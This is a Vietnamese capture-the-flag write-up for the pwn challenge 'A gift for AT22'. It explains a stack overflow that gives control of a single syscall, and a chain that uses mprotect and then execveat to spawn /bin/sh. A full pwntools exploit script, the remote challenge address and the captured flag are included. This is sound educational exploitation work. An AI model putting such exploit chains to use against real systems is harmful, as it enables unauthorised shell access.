# A gift for AT22
## Source code
```c
signed __int64 start()
{
  signed __int64 v0; // rax
  char buf[52]; // [rsp+0h] [rbp-100h] BYREF
  __int16 v3; // [rsp+34h] [rbp-CCh]
  __int64 v4; // [rsp+EDh] [rbp-13h]

  v0 = sys_write(1u, buf, sys_read(0, buf, 0x200u));
  if ( v3 == 59 )
    exit(v4);
  return sys_exit(v4);
}
```

<img width="994" height="1046" alt="image" src="https://github.com/user-attachments/assets/784ae5d1-0f49-459f-b2c5-3967cd181ca4" />


Code bài này cực kì rõ ràng và dễ đọc tuy nhiên cách giải không có dễ chút nào
## Bug
Bug của bài khá rõ ràng khi chỉ cần không nhập byte 0x3b vào rax thì ta sẽ được phép syscall thêm một lần nữa tuy nhiên các agrument gồm rdi, rsi, rdx, rax mình có thể control được lun
## How to solve
Thì ban đầu mình cũng chẳng biết làm gì vì chỉ có một lần syscall, tuy nhiên vì vẫn có thể đè saved rip để nhảy vào hàm đó lại một lần nữa
- Đây chính là offset đến saved rip

<img width="1117" height="132" alt="image" src="https://github.com/user-attachments/assets/a7e68208-3434-4e41-9c66-22d53133eb47" />


Còn syscall thì giờ syscall với opcode là gì mới là một vấn đề. Để mà thực thi shell chỉ trong một lần syscall thì em chỉ biết có execve và execveat mà cả 2 đều cần phải có ptr trỏ đến `/bin/sh`, trong khi bài chỉ có stack là có quyền write mà lại không có cách nào leak stack được

<img width="1178" height="137" alt="image" src="https://github.com/user-attachments/assets/9af673cf-0a44-4c1e-b187-548ab26cacb3" />


Vậy giờ phải làm sao để getshell đây.Em đã ngồi nhìn vào đống code asm của bài chắc cũng phải 2 tiếng mà không thấy có cái syscall nào khả thi để leak stack hay làm gì đó hữu ích để lấy shell 
- Bỗng nhiên em nhớ tới bài Ccrash (recruitment 2025) có hàm `mprotect` thì lúc đầu em cũng chỉ biết là nó set up quyền của các cái vùng thôi thì hôm đấy em lại thắc mắc set up các agrument như nào.Kết hợp với bài này thì hàm `mprotect` có thể giúp em biến binary nơi đã có sẵn địa chỉ vì bài này no pie từ nơi không có quyền write thành nơi có quyền write

<img width="864" height="238" alt="image" src="https://github.com/user-attachments/assets/bf93572f-00dd-466e-ac3f-6c60a46cea16" />


Sau khi đổi quyền của binary rồi giờ mình làm gì tiếp. Ở đây ta có 2 hướng một là cho execveat luôn với điều kiện permission chỉ là read write, em đã xem xét tham số khi execveat và em thấy  mọi thứ đều thỏa mãn; hướng thứ 2 là nếu ta chỉnh quyền của binary thành read write execute và nhập shellcode vào binary sau đó cho nó chạy shellcode của mình là có shell rồi

<img width="1865" height="79" alt="image" src="https://github.com/user-attachments/assets/cad00daa-1dc1-4d10-bd96-17476a0634bc" />


Giờ đầu tiên mình set up để syscall mprotect.Ta có tham số của mprotect gồm  rax là opcode 10, rdi là nơi bắt đầu (cần phải chia hết cho 0x1000 ), rsi là độ dài của vùng cần thay đổi quyền kể từ nơi bắt đầu, rdx chính là các flag đại diện cho các permission.

<img width="865" height="315" alt="image" src="https://github.com/user-attachments/assets/0ed2f342-dab5-434e-836a-595e5d8710b8" />


Tương ứng với mỗi permission có một giá trị riêng và nếu muốn set up nhiều permission thì chỉ cần cộng nó lại là xong (3 sẽ là read write)
- Vì muốn tối ưu thời gian nên em sẽ làm execvat luôn mà execveat chỉ cần binary có read write permission là đủ

<img width="758" height="121" alt="image" src="https://github.com/user-attachments/assets/8ea71e7e-d84f-48e5-b658-dee11597b82e" />


Sau khi syscall thì quyền của binary đã được thay đổi thành read write

<img width="974" height="147" alt="image" src="https://github.com/user-attachments/assets/37d28936-e7e4-4f0b-9ead-ed28750332a6" />


Giờ thì tới bước set up cho execveat, ta có execveat có tận 5 tham số tuy nhiên đa phần khi tạo shell thì chỉ cần rsi chứa ptr trỏ đến `/bin/sh` là được còn lại tất cả đều null.
- Vì cần ptr trỏ tới chuỗi `/bin/sh` nên ta phải nhập nó vào binary rồi lấy địa chỉ tại đó để bỏ vào rsi là xong

<img width="887" height="150" alt="image" src="https://github.com/user-attachments/assets/112bbc74-1ef4-42ea-a469-8d71461622bd" />


## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./gift', checksec=False)
# libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('62.171.183.36', 45373)
else:
    p = process(exe.path)
input()

s(b'a'*52+p32(10)+b'b'*69+p64(3)+b'c'*68+p64(0x1000)+b'd'*28+p64(0x400000)+b'e'*11+p64(0x400400)+p64(0x40100B))

input()

s(b'/bin/sh'+b'\0'+b'a'*44+p32(0x142)+b'b'*69+p64(0)+b'c'*68+p64(0x400300)+b'd'*28+p64(0)+b'e'*11+p64(0x400400)+p64(0x401004))

#KCSC{a_gift_4_at22_9a7ac0748222ce7b}
ia()

```
## Kinh nghiệm và bài học rút ra
- Thiệt sự thì em thấy shellcode cực kì khó và nếu không phải do gần đây em lôi mấy đề recruitment các năm trước ra giải sau đó ngồi tìm hiểu thêm về tham số của một vài hàm thì chắc em cũng không thể nào tự giải được bài này
- Bài giúp em biết nhiều hơn về shellcode cũng như về cách set up tham số của các một số hàm mới
